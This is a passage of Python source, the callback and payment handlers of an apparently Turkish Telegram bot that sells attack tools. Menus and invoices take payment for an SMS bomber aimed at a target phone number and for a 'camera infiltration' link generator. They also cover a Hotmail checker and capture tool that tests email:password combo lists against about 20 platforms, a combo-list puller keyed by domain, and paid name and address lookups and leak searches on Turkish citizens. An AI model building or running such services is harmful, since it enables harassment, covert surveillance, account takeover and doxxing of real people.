                    "📌 Desteklenen: echo, değişken, function, if/else, array…\n"
                    "⚠️ Otomatik çeviri — sonucu kontrol et!",
                    parse_mode="HTML"
                )
                return
            if data == "tool_smsbomb":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                with _SMS_LOCK:
                    if uid in _SMS_SESSIONS and _SMS_SESSIONS[uid].get("running"):
                        try:
                            bot_instance.answer_callback_query(call.id, "⚠️ Aktif bombardıman var!", show_alert=True)
                        except Exception:
                            pass
                        return
                if not is_premium_sms(uid):
                    total, _, _ = ref_get_stats(uid, "sms")
                    mod = total % REF_SMS_NEEDED
                    to_go = REF_SMS_NEEDED if total == 0 else (REF_SMS_NEEDED if mod == 0 else REF_SMS_NEEDED - mod)
                    mk = InlineKeyboardMarkup(row_width=1)
                    mk.add(_btn("Davet et — 1 gün kazan", "ref_panel_sms", icon="gift"))
                    mk.add(_btn(f"Sınırsız — {SMS_PRICE}", "buy_sms", icon="sms"))
                    mk.add(_btn("Araçlar", "goto_tools", icon="tools"))
                    bot_instance.send_message(
                        call.message.chat.id,
                        "💣 <b>SMS Bomber</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━━\n"
                        "🔒 Free kullanıcılar için kilitli.\n\n"
                        f"🎁 <b>{REF_SMS_NEEDED} arkadaş davet</b> → {REF_SMS_DAYS} gün kullanım\n"
                        f"⭐ <b>{SMS_PRICE} yıldız</b> → sınırsız kullanım\n\n"
                        f"📊 Davet: <b>{total}</b> · Kalan: <b>{to_go}</b>\n"
                        f"⏱ Erişim: <b>{sms_access_left(uid)}</b>",
                        reply_markup=mk,
                        parse_mode="HTML"
                    )
                    return
                mk = InlineKeyboardMarkup(row_width=1)
                mk.add(_btn("Davet et — Kazan", "ref_panel_sms", icon="gift"))
                until = db_get(uid, "premium_sms_until") or ""
                if until not in ("lifetime", "omur", "∞"):
                    mk.add(_btn(f"Sınırsız — {SMS_PRICE}", "buy_sms", icon="sms"))
                m = bot_instance.send_message(
                    call.message.chat.id,
                    "💣 <b>SMS Bomber</b>\n"
                    f"⏱ Erişim: <b>{sms_access_left(uid)}</b>\n"
                    "📱 Hedef numarayı girin:\nÖrnek: <code>5306524123</code>",
                    reply_markup=mk,
                    parse_mode="HTML"
                )
                register_step(bot_instance, m, lambda m: _sms_step1_number(m, bot_instance))
                return

            if data == "camera_cancel":
                try:
                    bot_instance.answer_callback_query(call.id, "İptal edildi")
                except Exception:
                    pass
                # State tamamen kapat — bir daha token sormasın
                USER_STATES.pop(uid, None)
                _clear_camera_state(bot_instance, uid, call.message.chat.id, mark_cancel=True)
                try:
                    bot_instance.edit_message_text(
                        "❌ <b>Kamera Sızma iptal edildi.</b>\n\n"
                        "Tekrar kullanmak istersen Araçlar → <b>Kamera Sızma</b> seç.",
                        call.message.chat.id,
                        call.message.message_id,
                        parse_mode="HTML",
                        reply_markup=None,
                    )
                except Exception:
                    try:
                        bot_instance.edit_message_reply_markup(
                            call.message.chat.id, call.message.message_id, reply_markup=None
                        )
                    except Exception:
                        pass
                    bot_instance.send_message(
                        call.message.chat.id,
                        "❌ <b>Kamera Sızma iptal edildi.</b>",
                        parse_mode="HTML",
                    )
                return

            if data == "tool_camera":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                # İptal butonundan hemen sonra tekrar token SORMA
                last_c = _CAMERA_CANCEL_TS.get(uid) or 0
                if time.time() - last_c < 5:
                    return
                if not is_premium_camera(uid):
                    mk = InlineKeyboardMarkup(row_width=1)
                    mk.add(_btn(f"Üyelik Satın Al — {CAMERA_PRICE}", "buy_camera", "success", icon="premium"))
                    mk.add(_btn("Araçlar", "goto_tools", icon="tools"))
                    bot_instance.send_message(
                        call.message.chat.id,
                        "📷 <b>Kamera Sızma</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━━\n"
                        "🔒 Bu servis üyelik gerektirir.\n\n"
                        f"⭐ <b>{CAMERA_PRICE} yıldız</b> → sınırsız kullanım\n\n"
                        "Kendi bot tokenin ile kamera erişim bağlantısı oluşturursun.",
                        reply_markup=mk,
                        parse_mode="HTML"
                    )
                    return

                # Üye / admin → sadece kullanıcı özellikle seçtiyse token iste
                try:
                    bot_instance.clear_step_handler_by_chat_id(call.message.chat.id)
                except Exception:
                    pass
                USER_STATES[uid] = {"action": "camera_token"}
                mk = InlineKeyboardMarkup(row_width=1)
                mk.add(_btn("Iptal", "camera_cancel", "danger", icon="back"))
                m = bot_instance.send_message(
                    call.message.chat.id,
                    "📷 <b>Kamera Sızma</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "🔑 Lütfen <b>Telegram Bot Token</b> gönderin:\n\n"
                    "İstemiyorsan alttaki <b>❌ İptal</b> butonuna bas.",
                    reply_markup=mk,
                    parse_mode="HTML"
                )
                register_step(bot_instance, m, lambda m: _process_camera_token(m, bot_instance))
                return

            if data == "buy_camera":
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title="Kamera Sızma Üyelik",
                        description="Kamera sızma link oluşturma — sınırsız üyelik",
                        invoice_payload="camera",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label="Kamera Sızma", amount=CAMERA_PRICE)],
                    )
                    bot_instance.answer_callback_query(call.id)
                except Exception as e:
                    try:
                        bot_instance.answer_callback_query(call.id, str(e)[:180], show_alert=True)
                    except Exception:
                        pass
                return

            if data == "tool_hotmail":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                try:
                    user_name = get_user_name(uid)
                    keywords = get_user_keywords(uid)
                    limit_text = get_keyword_limit_text(uid)
                    is_prem = is_premium(uid)
                    capture_left = get_capture_limit_text(uid)
                    kw_txt = ", ".join(keywords) if keywords else "-"
                    txt = (
                        "📧 <b>HOTMAIL CHECKER & CAPTURE</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━━\n"
                        f"👤 Kullanıcı: {user_name}\n"
                        f"🔖 Keyword: {kw_txt}\n"
                        f"📊 Keyword Limit: {limit_text}\n"
                        f"📧 Hotmail: {'⭐ Premium (Sınırsız)' if is_prem else f'🆓 Free ({FREE_CHECK_LIMIT} satır)'}\n"
                        f"📸 Capture: {'⭐ Premium (Sınırsız)' if is_prem else f'🆓 Free ({capture_left} kaldı)'}\n"
                        "📌 Aşağıdaki menüden işlem yapın:"
                    )
                    kb = hotmail_keyboard(uid)
                    try:
                        bot_instance.edit_message_text(
                            txt, call.message.chat.id, call.message.message_id,
                            reply_markup=kb, parse_mode="HTML"
                        )
                    except Exception:
                        bot_instance.send_message(
                            call.message.chat.id, txt, reply_markup=kb, parse_mode="HTML"
                        )
                except Exception as e:
                    print(f"[HOTMAIL MENU ERROR] {e}"); log_bot_error("hotmail", e)
                    import traceback; traceback.print_exc()
                    try:
                        bot_instance.send_message(
                            call.message.chat.id,
                            "📧 <b>HOTMAIL CHECKER</b>\nMenüyü açıyorum...",
                            reply_markup=hotmail_keyboard(uid),
                            parse_mode="HTML"
                        )
                    except Exception as e2:
                        print(f"[HOTMAIL FATAL] {e2}")
                        try:
                            bot_instance.answer_callback_query(call.id, f"Hata: {e}", show_alert=True)
                        except Exception:
                            pass
                return
            if data == "hotmail_start":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                is_prem = is_premium(uid)
                limit = PREMIUM_CHECK_LIMIT if is_prem else FREE_CHECK_LIMIT
                m = bot_instance.send_message(call.message.chat.id,
                    f"📧 **Hotmail Checker**\n📌 Limit: {limit} satır\n"
                    f"🔖 Keyword Limit: {get_keyword_limit_text(uid)}\n"
                    f"{'⭐ Premium' if is_prem else '🆓 Free'}\n"
                    f"Lütfen combo dosyasını (email:password) gönderin.")
                register_step(bot_instance, m, lambda m: _process_hotmail_file(m, bot_instance))
                return
            if data == "hotmail_addkw":
                if not can_add_keyword(uid):
                    try: bot_instance.answer_callback_query(call.id, f"❌ Keyword limiti dolu! Maksimum: {get_keyword_limit_text(uid)}", show_alert=True)
                    except: pass
                    return
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id,
                    f"➕ **Keyword Ekle**\nMevcut: {', '.join(get_user_keywords(uid))}\n"
                    f"Limit: {get_keyword_limit_text(uid)}\nEklemek istediğin keyword'ü yaz:")
                register_step(bot_instance, m, lambda m: _process_add_keyword(m, bot_instance, uid))
                return
            if data == "hotmail_delkw":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id,
                    f"🗑️ **Keyword Sil**\nMevcut: {', '.join(get_user_keywords(uid))}\n"
                    f"Silmek istediğin keyword'ü yaz:")
                register_step(bot_instance, m, lambda m: _process_del_keyword(m, bot_instance, uid))
                return
            if data == "hotmail_resetkw":
                set_user_keywords(uid, ["tiktok","instagram","netflix"])
                try: bot_instance.answer_callback_query(call.id, "✅ Keywordler varsayılana sıfırlandı!", show_alert=True)
                except: pass
                return
            if data == "capture_menu":
                if not can_use_capture(uid):
                    try: bot_instance.answer_callback_query(call.id, f"❌ Capture hakkınız doldu!", show_alert=True)
                    except: pass
                    return
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                try:
                    bot_instance.edit_message_text(
                        f"📸 **CAPTURE TOOL**\n━━━━━━━━━━━━━━━━━━━━━\n"
                        f"👤 Kullanıcı: {get_user_name(uid)}\n📊 Platform: 20 Farklı\n"
                        f"{'⭐ Premium (Sınırsız)' if is_premium(uid) else f'🆓 Free ({get_capture_limit_text(uid)} kaldı)'}\n"
                        f"📌 Aşağıdan platform seçin:",
                        call.message.chat.id, call.message.message_id, reply_markup=capture_keyboard(uid))
                except:
                    bot_instance.send_message(call.message.chat.id, "📸 **CAPTURE TOOL**", reply_markup=capture_keyboard(uid))
                return
            if data == "goto_hotmail":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                try:
                    bot_instance.edit_message_text("📧 **HOTMAIL CHECKER & CAPTURE**\n📌 Aşağıdaki menüden işlem yapın:",
                                                   call.message.chat.id, call.message.message_id, reply_markup=hotmail_keyboard(uid))
                except: pass
                return
            if data == "capture_all":
                if not is_premium(uid):
                    try: bot_instance.answer_callback_query(call.id, "🔒 Bu özellik sadece Premium!", show_alert=True)
                    except: pass
                    return
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id, "📸 **Tüm Platformlar**\nLütfen combo dosyasını gönderin.")
                register_step(bot_instance, m, lambda m: _process_capture_file(m, bot_instance, None))
                return
            if data.startswith("capture_"):
                try:
                    num = int(data.split("_")[1])
                    if num in CAPTURE_APPS:
                        target_app = CAPTURE_APPS[num]; platform_name = CAPTURE_NAMES[num]
                        try: bot_instance.answer_callback_query(call.id)
                        except: pass
                        m = bot_instance.send_message(call.message.chat.id,
                            f"📸 **{platform_name} Seçildi**\nLütfen combo dosyasını gönderin.")
                        register_step(bot_instance, m, lambda m: _process_capture_file(m, bot_instance, target_app))
                except: pass
                return
            if data.startswith("tool_"):
                key = data[5:]
                if key == "video":
                    m = bot_instance.send_message(call.message.chat.id, s(uid, "video_ask"))
                    register_step(bot_instance, m, lambda m: _process_video(m, bot_instance))
                elif key == "predunyam":
                    _run_predunyam(call.message.chat.id, uid, bot_instance)
                elif key == "php2py":
                    USER_STATES[uid] = {"action": "php2py"}
                    bot_instance.send_message(
                        call.message.chat.id,
                        "🐍 <b>PHP → Python</b>\n.php dosyası veya PHP kodu gönder.",
                        parse_mode="HTML"
                    )
                elif key == "addbot":
                    USER_STATES[uid] = {"action": "addbot"}
                    bot_instance.send_message(
                        call.message.chat.id,
                        "🤖 Bot Token gönder:\n<code>123456:AAHxxx</code>",
                        parse_mode="HTML"
                    )
                elif key in ("proxycheck","urlscan"):
                    prompt = TOOL_PROMPTS.get(lang(uid), TOOL_PROMPTS["tr"]).get(key)
                    m = bot_instance.send_message(call.message.chat.id, prompt)
                    register_step(bot_instance, m, lambda m: _process_special_tool(m, key, bot_instance))
                elif key in TOOLS_API:
                    prompt = TOOL_PROMPTS.get(lang(uid), TOOL_PROMPTS["tr"]).get(key)
                    m = bot_instance.send_message(call.message.chat.id, prompt)
                    register_step(bot_instance, m, lambda m: _process_generic_tool(m, key, bot_instance))
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                return
            if data.startswith("tr_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                key = data[3:]
                # vesika kaldırıldı
                if key == "vesika":
                    bot_instance.send_message(
                        call.message.chat.id,
                        "❌ Vesika sorgusu kaldırıldı.\n🎓 E-Okul kullanabilirsiniz.",
                        reply_markup=turkey_kb(uid),
                        parse_mode="HTML",
                    )
                    return
                # Ad Soyad → wizard
                if key == "adsoyad":
                    if not turkey_can_query(uid):
                        bot_instance.send_message(
                            call.message.chat.id,
                            turkey_no_balance_text(uid),
                            reply_markup=turkey_packages_kb(),
                            parse_mode="HTML",
                        )
                        return
                    _start_adsoyad_wizard(call.message.chat.id, uid, bot_instance)
                    return
                if not turkey_can_query(uid):
                    bot_instance.send_message(
                        call.message.chat.id,
                        turkey_no_balance_text(uid),
                        reply_markup=turkey_packages_kb(),
                        parse_mode="HTML",
                    )
                    return
                prompt = TURKEY_PROMPTS.get(lang(uid), TURKEY_PROMPTS["tr"]).get(key, s(uid, "enter_val"))
                ask = str(prompt) + "\n\n" + turkey_status_text(uid)
                m = bot_instance.send_message(call.message.chat.id, ask, parse_mode="HTML")
                register_step(bot_instance, m, lambda m, k=key: _process_turkey(m, k, bot_instance))
                return

            # ── Ad Soyad wizard butonları ──
            if data == "adsoyad_cancel":
                USER_STATES.pop(uid, None)
                try:
                    bot_instance.answer_callback_query(call.id, "İptal edildi")
                except Exception:
                    pass
                bot_instance.send_message(call.message.chat.id, "❌ Ad Soyad sorgusu iptal edildi.", reply_markup=turkey_kb(uid))
                return
            if data.startswith("adsoyad_ok_"):
                step = data.replace("adsoyad_ok_", "")
                st = USER_STATES.get(uid) or {}
                if st.get("action") != "adsoyad_wizard":
                    try: bot_instance.answer_callback_query(call.id, "Oturum yok", show_alert=True)
                    except: pass
                    return
                try: bot_instance.answer_callback_query(call.id, "Onaylandı")
                except: pass
                if step == "ad":
                    _adsoyad_ask_soyad(call.message.chat.id, uid, bot_instance)
                elif step == "soyad":
                    _adsoyad_ask_il(call.message.chat.id, uid, bot_instance)
                elif step == "il":
                    _adsoyad_ask_ilce(call.message.chat.id, uid, bot_instance)
                elif step == "ilce":
                    _adsoyad_run_query(call.message.chat.id, uid, bot_instance)
                return
            if data.startswith("adsoyad_fix_"):
                step = data.replace("adsoyad_fix_", "")
                st = USER_STATES.get(uid) or {}
                if st.get("action") != "adsoyad_wizard":
                    return
                st["step"] = step
                if step == "ad":
                    st["ad"] = ""
                elif step == "soyad":
                    st["soyad"] = ""
                elif step == "il":
                    st["il"] = ""
                elif step == "ilce":
                    st["ilce"] = ""
                USER_STATES[uid] = st
                try: bot_instance.answer_callback_query(call.id, "Düzelt")
                except: pass
                labels = {"ad": "Ad", "soyad": "Soyad", "il": "İl", "ilce": "İlçe"}
                bot_instance.send_message(
                    call.message.chat.id,
                    f"✏️ Yeni <b>{labels.get(step, step)}</b> yazın:",
                    parse_mode="HTML",
                    reply_markup=_adsoyad_cancel_kb(),
                )
                return
            if data == "adsoyad_skip_il":
                st = USER_STATES.get(uid) or {}
                if st.get("action") != "adsoyad_wizard":
                    return
                st["il"] = ""
                USER_STATES[uid] = st
                try: bot_instance.answer_callback_query(call.id, "İl atlandı")
                except: pass
                _adsoyad_ask_ilce(call.message.chat.id, uid, bot_instance)
                return
            if data == "adsoyad_skip_ilce":
                st = USER_STATES.get(uid) or {}
                if st.get("action") != "adsoyad_wizard":
                    return
                st["ilce"] = ""
                USER_STATES[uid] = st
                try: bot_instance.answer_callback_query(call.id, "İlçe atlandı")
                except: pass
                _adsoyad_run_query(call.message.chat.id, uid, bot_instance)
                return
            if data.startswith("ls_"):
                if not is_premium_osint(uid):
                    try: bot_instance.answer_callback_query(call.id, "🌍 OSINT Premium gerekli!", show_alert=True)
                    except: pass
                    return
                key = data[3:]
                info = LEAKSIGHTS_API.get(key, {})
                m = bot_instance.send_message(call.message.chat.id,
                    s(uid, "ls_ask", icon=info.get("icon","🔍"),
                      tool=info.get(lang(uid), info.get("tr", key))))
                register_step(bot_instance, m, lambda m: _process_ls(m, key, bot_instance))
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                return
            if data.startswith("adm_"):
                if uid != ADMIN_ID:
                    try: bot_instance.answer_callback_query(call.id, s(uid, "admin_only"), show_alert=True)
                    except: pass
                    return
                _handle_admin_cb(call, data[4:], bot_instance)
                return
            
            
            if data == "combo_api_menu":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                _show_api_menu(call.message.chat.id, uid, bot_instance,
                               edit=(call.message.chat.id, call.message.message_id))
                return

            if data == "combo_start_from_api":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                free_left = max(0, COMBO_FREE_LIMIT - combo_get_free_used(uid))
                bal = combo_get_balance(uid)
                pref = api_pref(uid)
                if pref < 0:
                    api_name = "Tüm API'ler"
                elif 0 <= pref < len(API_LIST):
                    api_name = API_LIST[pref]["name"]
                else:
                    api_name = "Tüm API'ler"
                info = (
                    "📦 <b>COMBO ÇEK</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "🌐 Domain yaz:\n"
                    "• <code>netflix.com</code>\n"
                    "• <code>netflix.com 100</code>\n\n"
                    + f"🔌 API: <b>{api_name}</b>\n"
                    + f"🆓 Free: <b>{free_left}</b>/{COMBO_FREE_LIMIT} (max {COMBO_FREE_MAX_LINES} satır)\n"
                    + f"💰 Bakiye: <b>{bal}</b>"
                )
                mk = InlineKeyboardMarkup(row_width=1)
                mk.add(_btn("Paket Satin Al", "combo_packages", "success", icon="premium"))
                mk.add(_btn("API Degistir", "combo_api_menu", "primary", icon="settings"))
                m = bot_instance.send_message(call.message.chat.id, info, reply_markup=mk, parse_mode="HTML")
                register_step(bot_instance, m, lambda m: _process_combo(m, bot_instance))
                return

            if data == "combo_packages":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                free_left = max(0, COMBO_FREE_LIMIT - combo_get_free_used(uid))
                bal = combo_get_balance(uid)
                txt = (
                    "📦 <b>COMBO PAKETLERİ</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    + f"🆓 Free: <b>{free_left}</b>/{COMBO_FREE_LIMIT}\n"
                    + f"💰 Bakiye: <b>{bal}</b>\n\n"
                    + f"• <b>10</b> sorgu → {COMBO_PRICE_10}⭐\n"
                    + f"• <b>25</b> sorgu → {COMBO_PRICE_25}⭐\n"
                    + f"• <b>50</b> sorgu → {COMBO_PRICE_50}⭐\n"
                    + f"• <b>100</b> sorgu → {COMBO_PRICE_100}⭐"
                )
                try:
                    bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=combo_packages_kb(), parse_mode="HTML")
                except Exception:
                    bot_instance.send_message(call.message.chat.id, txt, reply_markup=combo_packages_kb(), parse_mode="HTML")
                return

            if data == "tool_mobius":
                try:
                    bot_instance.answer_callback_query(call.id, "Bu servis kaldırıldı", show_alert=True)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "❌ <b>Bu servis kaldırıldı.</b>\n"
                    "Telegram OSINT ve Telegram ID sorgu artık aktif değil.\n\n"
                    "🛠 Araçlar menüsünden diğer servisleri kullanabilirsin.",
                    reply_markup=tools_kb(uid),
                    parse_mode="HTML",
                )
                return

            if data == "mobius_stats":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                free_used = mobius_get_free_used(uid)
                free_left = max(0, MOBIUS_FREE_LIMIT - free_used)
                bal = mobius_get_balance(uid)
                total = mobius_get_total(uid)
                txt = (
                    "📊 <b>TELEGRAM OSINT İSTATİSTİK</b>\n"
                    f"🔍 Toplam: <b>{total}</b>\n"
                    f"🆓 Free: <b>{free_used}</b>/{MOBIUS_FREE_LIMIT} (kalan {free_left})\n"
                    f"💰 Bakiye: <b>{bal}</b>"
                )
                if uid == ADMIN_ID:
                    txt += "\n👑 Admin — Sınırsız"
                bot_instance.send_message(call.message.chat.id, txt, parse_mode="HTML")
                return

            # ── Türkiye bakiye / paket ──
            if data == "turkey_packages":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                txt = (
                    "💎 <b>TÜRKİYE SORGU PAKETLERİ</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"{turkey_status_text(uid)}\n\n"
                    "📦 <b>Hak paketleri</b> (bakiye ekler)\n"
                    "• 20 hak — 45 ⭐\n"
                    "• 45 hak — 68 ⭐\n"
                    "• 65 hak — 89 ⭐\n"
                    "• 85 hak — 120 ⭐\n"
                    "• 100 hak — 200 ⭐\n\n"
                    "⏱ <b>Süre paketleri</b> (süre boyunca sınırsız)\n"
                    "• 3 Günlük — 100 ⭐\n"
                    "• Haftalık (7g) — 300 ⭐\n"
                    "• Aylık (30g) — 500 ⭐\n\n"
                    "💬 Sınırsız kalıcı hak için: @dijitaliz"
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=turkey_packages_kb(), parse_mode="HTML",
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt,
                        reply_markup=turkey_packages_kb(), parse_mode="HTML",
                    )
                return

            if data == "turkey_unlimited_info":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "💬 <b>Sınırsız Türkiye sorgu</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "Kalıcı / özel paket için iletişime geç:\n"
                    "👤 <b>@dijitaliz</b>",
                    parse_mode="HTML",
                )
                return

            if data.startswith("turkey_buy_q_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                qty_s = data.replace("turkey_buy_q_", "")
                pkg_map = {
                    "20": TURKEY_PKG_20,
                    "45": TURKEY_PKG_45,
                    "65": TURKEY_PKG_65,
                    "85": TURKEY_PKG_85,
                    "100": TURKEY_PKG_100,
                }
                if qty_s not in pkg_map:
                    bot_instance.send_message(call.message.chat.id, "❌ Geçersiz paket")
                    return
                qty, stars = pkg_map[qty_s]
                try:
                    bot_instance.send_invoice(
                        call.message.chat.id,
                        title=f"Türkiye {qty} Sorgu Hakkı",
                        description=f"{qty} adet Türkiye sorgu bakiyesi",
                        invoice_payload=f"turkey_q_{qty_s}",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label=f"{qty} TR Sorgu", amount=stars)],
                    )
                except Exception as e:
                    bot_instance.send_message(call.message.chat.id, f"❌ Fatura hatası: {e}")
                return

            if data.startswith("turkey_buy_t_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                days_s = data.replace("turkey_buy_t_", "")
                pkg_map = {
                    "3": TURKEY_TIME_3D,
                    "7": TURKEY_TIME_7D,
                    "30": TURKEY_TIME_30D,
                }
                if days_s not in pkg_map:
                    bot_instance.send_message(call.message.chat.id, "❌ Geçersiz paket")
                    return
                days, stars = pkg_map[days_s]
                labels = {"3": "3 Günlük", "7": "Haftalık", "30": "Aylık"}
                try:
                    bot_instance.send_invoice(
                        call.message.chat.id,
                        title=f"Türkiye {labels.get(days_s, days_s)} Sınırsız",
                        description=f"{days} gün boyunca sınırsız Türkiye sorgu",
                        invoice_payload=f"turkey_t_{days_s}",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label=f"TR {labels.get(days_s)}", amount=stars)],
                    )
                except Exception as e:
                    bot_instance.send_message(call.message.chat.id, f"❌ Fatura hatası: {e}")
                return

            if data.startswith("mobius_buy_"):
                pkg = data.replace("mobius_buy_", "")
                pkg_map = {
                    "15": (MOBIUS_PACKAGE_15, MOBIUS_PRICE_15, "15 Telegram OSINT"),
                    "75": (MOBIUS_PACKAGE_75, MOBIUS_PRICE_75, "75 Telegram OSINT"),
                    "300": (MOBIUS_PACKAGE_300, MOBIUS_PRICE_300, "300 Telegram OSINT"),
                    "1000": (MOBIUS_PACKAGE_1000, MOBIUS_PRICE_1000, "1000 Telegram OSINT"),
                }
                if pkg not in pkg_map:
                    try:
                        bot_instance.answer_callback_query(call.id, "❌ Geçersiz!", show_alert=True)
                    except Exception:
                        pass
                    return
                qty, stars, label = pkg_map[pkg]
                prices = [LabeledPrice(label=label, amount=stars)]
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title=f"🔍 {label}",
                        description=f"{qty} Telegram OSINT sorgu hakkı",
                        invoice_payload=f"mobius_{pkg}",
                        provider_token="",
                        currency="XTR",
                        prices=prices,
                    )
                    bot_instance.answer_callback_query(call.id, "✅ Fatura!")
                except Exception as e:
                    try:
                        bot_instance.answer_callback_query(call.id, f"❌ {e}", show_alert=True)
                    except Exception:
                        pass
                return

            if data == "vesika_packages":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                bal = vesika_get_balance(uid)
                txt = (
                    "🪪 <b>VESİKA PAKETLERİ</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    + f"💰 Bakiye: <b>{bal}</b>\n\n"
                    + "Free yok — sadece yıldız.\n"
                    + f"• {VESIKA_PACKAGE_5} → {VESIKA_PRICE_5}⭐\n"
                    + f"• {VESIKA_PACKAGE_15} → {VESIKA_PRICE_15}⭐\n"
                    + f"• {VESIKA_PACKAGE_30} → {VESIKA_PRICE_30}⭐"
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=vesika_packages_kb(), parse_mode="HTML",
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt,
                        reply_markup=vesika_packages_kb(), parse_mode="HTML",
                    )
                return

            if data.startswith("vesika_buy_"):
                pkg = data.replace("vesika_buy_", "")
                pkg_map = {
                    "5": (VESIKA_PACKAGE_5, VESIKA_PRICE_5, "5 Vesika"),
                    "15": (VESIKA_PACKAGE_15, VESIKA_PRICE_15, "15 Vesika"),
                    "30": (VESIKA_PACKAGE_30, VESIKA_PRICE_30, "30 Vesika"),
                }
                if pkg not in pkg_map:
                    try:
                        bot_instance.answer_callback_query(call.id, "❌ Geçersiz!", show_alert=True)
                    except Exception:
                        pass
                    return
                qty, stars, label = pkg_map[pkg]
                prices = [LabeledPrice(label=label, amount=stars)]
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title=f"🪪 {label}",
                        description=f"{qty} vesika sorgu hakkı",
                        invoice_payload=f"vesika_{pkg}",
                        provider_token="",
                        currency="XTR",
                        prices=prices,
                    )
                    bot_instance.answer_callback_query(call.id, "✅ Fatura!")
                except Exception as e:
                    try:
                        bot_instance.answer_callback_query(call.id, f"❌ {e}", show_alert=True)
                    except Exception:
                        pass
                return

            if data.startswith("combo_buy_"):
                pkg = data.replace("combo_buy_", "")
                pkg_map = {
                    "10": (COMBO_PACKAGE_10, COMBO_PRICE_10, "10 Sorgu"),
                    "25": (COMBO_PACKAGE_25, COMBO_PRICE_25, "25 Sorgu"),
                    "50": (COMBO_PACKAGE_50, COMBO_PRICE_50, "50 Sorgu"),
                    "100": (COMBO_PACKAGE_100, COMBO_PRICE_100, "100 Sorgu"),
                }
                if pkg not in pkg_map:
                    try:
                        bot_instance.answer_callback_query(call.id, "❌ Geçersiz!", show_alert=True)
                    except Exception:
                        pass
                    return
                qty, stars, label = pkg_map[pkg]
                prices = [LabeledPrice(label=label, amount=stars)]
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title=f"📦 {label}",
                        description=f"{qty} Combo sorgu hakkı",
                        invoice_payload=f"combo_{pkg}",
                        provider_token="",
                        currency="XTR",
                        prices=prices,
                    )
                    bot_instance.answer_callback_query(call.id, "✅ Fatura!")
                except Exception as e:
                    try:
                        bot_instance.answer_callback_query(call.id, f"❌ {e}", show_alert=True)
                    except Exception:
                        pass
                return

            if data.startswith("setapi_"):
                val = data[7:]
                if val == "default":
                    db_set(uid, "api_pref", -1)
                    try: bot_instance.answer_callback_query(call.id, "✅ Tüm API'ler")
                    except: pass
                else:
                    idx = int(val); db_set(uid, "api_pref", idx)
                    try: bot_instance.answer_callback_query(call.id, f"✅ {API_LIST[idx]['name']}")
                    except: pass
                _show_api_menu(call.message.chat.id, uid, bot_instance,
                               edit=(call.message.chat.id, call.message.message_id))
                return
        except Exception as e:
            import traceback
            print(f"[CALLBACK ERROR] data={getattr(call,'data',None)} err={e}")
            traceback.print_exc()
            try:
                bot_instance.answer_callback_query(call.id, "⚠️ Bir hata oluştu!", show_alert=True)
            except Exception:
                pass

    @bot_instance.pre_checkout_query_handler(func=lambda q: True)
    def precheckout(q):
        if enforce_ban(q.from_user.id):
            bot_instance.answer_pre_checkout_query(
                q.id, ok=False, error_message="Hesabınız yasaklandı. Ödeme yapılamaz."
            )
            return
        bot_instance.answer_pre_checkout_query(q.id, ok=True)

    @bot_instance.message_handler(content_types=["successful_payment"])
    def payment_ok(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
            return
        username = msg.from_user.username or msg.from_user.first_name or str(uid)
        payload = msg.successful_payment.invoice_payload


        
        if payload.startswith("tginfo_q_"):
            qty = payload.replace("tginfo_q_", "")
            pkg_map = {
                "10": TGINFO_PKG_10,
                "25": TGINFO_PKG_25,
                "45": TGINFO_PKG_45,
                "100": TGINFO_PKG_100,
                "500": TGINFO_PKG_500,
            }
            if qty in pkg_map:
                q, stars = pkg_map[qty]
                tginfo_add_balance(uid, q)
                try:
